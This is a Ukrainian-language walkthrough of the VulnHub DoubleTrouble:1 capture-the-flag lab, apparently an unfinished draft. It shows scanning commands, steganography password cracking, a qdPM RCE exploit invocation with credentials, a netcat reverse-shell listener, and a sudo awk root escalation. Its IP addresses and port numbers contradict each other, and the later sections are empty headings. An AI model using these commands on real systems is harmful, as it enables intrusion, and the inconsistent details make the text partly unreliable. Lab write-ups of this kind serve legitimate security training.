# DoubleTrouble: 1 — CTF Walkthrough

> **Платформа:** VulnHub  
> **Ціль:** DoubleTrouble: 1  
> **Рівень складності:** Medium  
> **Основні напрямки:** Network Enumeration, Web Enumeration, Credential Discovery, Remote Code Execution, FTP, Linux Privilege Escalation  
> **Мета:** Отримати початковий доступ до системи, підвищити привілеї до `root` та отримати фінальний прапор.

---

## Зміст

1. [Розвідка (Reconnaissance)](#1-розвідка-reconnaissance)
   - 1.1 Виявлення цільової машини
   - 1.2 Сканування портів та визначення сервісів
2. [Дослідження вебресурсу (Web Enumeration)](#2-дослідження-вебресурсу-web-enumeration)
   - 2.1 Пошук вебдиректорій
   - 2.2 Дослідження вебзастосунку
   - 2.3 Виявлення Remote Code Execution
   - 2.4 Перевірка Reverse Shell
3. [Виявлення облікових даних та аналіз системи](#3-виявлення-облікових-даних-та-аналіз-системи)
   - 3.1 Аналіз конфігураційних файлів
   - 3.2 Перевірка FTP-автентифікації
   - 3.3 Визначення версії ядра
   - 3.4 Пошук потенційної вразливості ядра
4. [Отримання початкового доступу (Initial Access)](#4-отримання-початкового-доступу-initial-access)
   - 4.1 Перевірка доступності портів Kali
   - 4.2 Отримання Reverse Shell
   - 4.3 Перехід до користувача `jangow01`
   - 4.4 Отримання User Flag
5. [Підвищення привілеїв (Privilege Escalation)](#5-підвищення-привілеїв-privilege-escalation)
   - 5.1 Аналіз конфігурації ядра
   - 5.2 Підготовка експлойта
   - 5.3 Обхід проблеми введення спеціальних символів
   - 5.4 Отримання root-доступу
6. [Отримання Root Flag](#6-отримання-root-flag)
7. [Підсумок ланцюжка атаки](#7-підсумок-ланцюжка-атаки)
8. [Продемонстровані навички та інструменти](#8-продемонстровані-навички-та-інструменти)
9. [Висновок](#9-висновок)

---

## 1. Розвідка (Reconnaissance)

### 1.1 Виявлення цільової машини

Для виявлення активних пристроїв у локальній віртуальній мережі використаємо утиліту `netdiscover`.

```bash
sudo netdiscover -r 192.168.56.0/24
```

**Результат:**

Цільову машину виявлено за IP-адресою:

```text
Target IP: 192.168.56.117
```

> **Примітка:** IP-адреси атакуючої та цільової машин можуть відрізнятися залежно від конфігурації віртуальної мережі. У цьому сценарії для Kali Linux використовується `192.168.56.108`, а для цільової машини — `192.168.56.118`. Перед повторенням команд необхідно перевірити фактичну адресу Kali.

### 1.2 Сканування портів та визначення сервісів

Для виявлення відкритих TCP-портів, визначення версій сервісів та запуску стандартних NSE-скриптів виконаємо повне сканування Nmap.

```bash
sudo nmap -sC -sV -p- 192.168.56.118
```

![nmap](./src/nmap.png)

**Результати сканування:**

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: qdPM | Login
```

---

## 2. Дослідження вебресурсу (Web Enumeration)

Перейдемо за адресою `192.168.56.117` на порт `80`:

![http page](./src/qdpmlogin.png)

**Результат**: виявлено вікно логіну на qdPM сервер

### 2.1 Пошук вебдиректорій

Для пошуку доступних директорій та файлів вебсервера використаємо `gobuster`.

```bash
dirb http://192.168.56.117
```

**Результат:** знайдено директорії:

```text
/backups
/uploads
/secret
```

![Результат dirb](./src/dirb.png)

Перейдемо по черзі за кожним посиланням:

- http://192.168.56.117/backups
Сторінка виглядає пустою

- http://192.168.56.117/uploads
На сторінці присутня пуста папка /users

- http://192.168.56.117/secret
На сторінці виявлено файл `doubletrouble.jpg`, завантажимо його та дослідимо:

```sh
wget http://192.168.56.117/secret/doubletrouble.jpg
```
![doubletrouble.jpg](./src/doubletrouble.png)


## 3. Виявлення облікових даних та аналіз системи

### 3.1 Аналіз файлу doubletrouble.jpg

При спробі виконати аналіз командою `steghide extract -sf doubletrouble.jpg` вимагає `passphrase`. Скористаємось інструментом `stegseek` та пребором паролів з вордліста `rockyou.txt`:

```sh
stegseek doubletrouble.jpg /usr/share/wordlists/rockyou.txt
```
![результат команди stegseek](./src/passphraseJpg.png)


**Результат**: виявлено passphrase та файл `creds.txt:

```text
passphrase: 92camaro
```
Виконаємо команду `steghide extract -sf doubletrouble.jpg` та введемо пароль `92camaro`:

![cat creds.txt](./src/credstxt.png)

**Результат**:

Вивлено облікові дані у файлі `creds.txt`:

```text
otisrush@localhost.com
otis666 
```

---

## 4. Отримання початкового доступу (Initial Access)

### 4.1 Перевірка доступності портів Kali

Спробуємо зайти через ssh за отриманими обліковими даними:

```sh
ssh otisrush@192.168.56.117
```
Пароль: `otis666`

**Результат**:

```sh
Permission denied
```
![ssh otis@192.168.56.117](./src/sshDenied.png)

Спробуємо ввести ті самі облікові дані на сторнці логіну `http://192.168.56.117`

**Результат**: успішний логін

![ssh otis@192.168.56.117](./src/qdPMloginSuccess.png)

Отже запустимо команду `searchsploit` для пошуку вразливостей ПЗ:

![ssh otis@192.168.56.117](./src/searchsploit.png)

Завантажимо 47954.py RCE, та спробуємо запустити з обліковими даними, щоб побачити шлях завантаження:

```sh
python3 47954.py -url http://192.168.56.117/ -u 'otisrush@localhost.com' -p 'otis666'
```

**Результат**:
Отримуємо шлях до папки завантажень:
```text
Backdoor uploaded at - > http://192.168.56.117//uploads/users/?cmd=whoami
```

Сама вразливість описується як можливість завантажити та викнати шкідливий код для отримання цільового доступу. З результату зрозуміло що файли потрапляють по шляху `/uploads/users` який ми виявили при пошуку директорій. Завантажити файли можна зайшовши в `details`.

![ssh otis@192.168.56.117](./src/details.png)

### 4.2 Отримання Reverse Shell

На Kali Linux запустимо Netcat listener на порту `444`:

```bash
nc -lvnp 444
```

Підготуємо команду Reverse Shell, скористаємось сайтом [PentestMonkey](https://github.com/pentestmonkey/php-reverse-shell):

![ssh otis@192.168.56.117](./src/downloadRevShell.png)

Перейдемо на сторінку `http://192.168.56.117/uploads/users` та запустимо `reverse shell`

Перевіримо listener:

![Netcat listener на порту 443](./src/ncat.png)

**Результат:** успішно встановлено зворотне підключення від цільової машини до Kali Linux.

Таким чином, отримано інтерактивну оболонку з контекстом користувача вебсервера `www-data`.

![nc -lvnp 4444](./src/revshellSuccess.png)

### 4.3 Отримання root-доступу

Перевірка sudo-привілеїв:

```bash
sudo -l
```
![sudo -L](./src/sudoL.png)

**Результат**:
Користувач має право виконувати під системою наступну команду:

```sh
User www-data may run the following commands on doubletrouble:
    (ALL : ALL) NOPASSWD: /usr/bin/awk
```

Скористаємось сайтом [GTFOBINS](https://gtfobins.org/gtfobins/awk/#shell):

![gtfobins.org](./src/gtofbins.png)

Запустимо команду:

```sh
sudo awk 'BEGIN { system("/bin/bash") }'
```

**Результат**: отрмано **root** права:

![root access obtained](./src/rootAccess1.png)

Перейшовши в папку `/home/root/` бачимо файл, - схоже віртуальна машина:

```text
doubletrouble.ova
```
![gtfobins.org](./src/dubltrublova.png)

Завантажимо файл на хостову машин:

```sh
cp doubletrouble.ova /var/www/html/

curl http://192.168.56.117/doubletrouble.ova -o doubletrouble1.ova
```

![gtfobins.org](./src/wgetova.png)

Зарустимо цю машину у `Virtual Box`, та запустимо команду:

```sh
sudo netdisover http://192.168.56.0/24
```
Визначивши адресу `http://192.168.56.119` проскануємо порти за допомогою `nmap`:

```sh
nmap -sC -sV -p- 192.168.56.119 -v
```

![nmap inner machine](./src/nmap2.png)

Відкриті порти:

```text
22/tcp open  ssh     OpenSSH 6.0p1 Debian 4+deb7u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.2.22 ((Debian))
```

Перейдемо за портом http на вебсторінку:

![inner machine web](./src/web2.png)

Бачимо логін форму для Адміністратора. Оскільки візуально немає зачіпок, скористаємось Burp Suite для перевірки запитів


### 5.4 



---

## 6. Отримання Root Flag



---

## 7. Підсумок ланцюжка атаки


---

## 8. Продемонстровані навички та інструменти

### 8.1 Продемонстровані навички


### 8.2 Використані інструменти



---

## 9. Висновок



### Основні висновки з погляду безпеки



---

**Платформа:** VulnHub  
**Машина:** DoubleTrouble: 1  
**Статус:** Completed  
**Результат:** Root Access Obtained
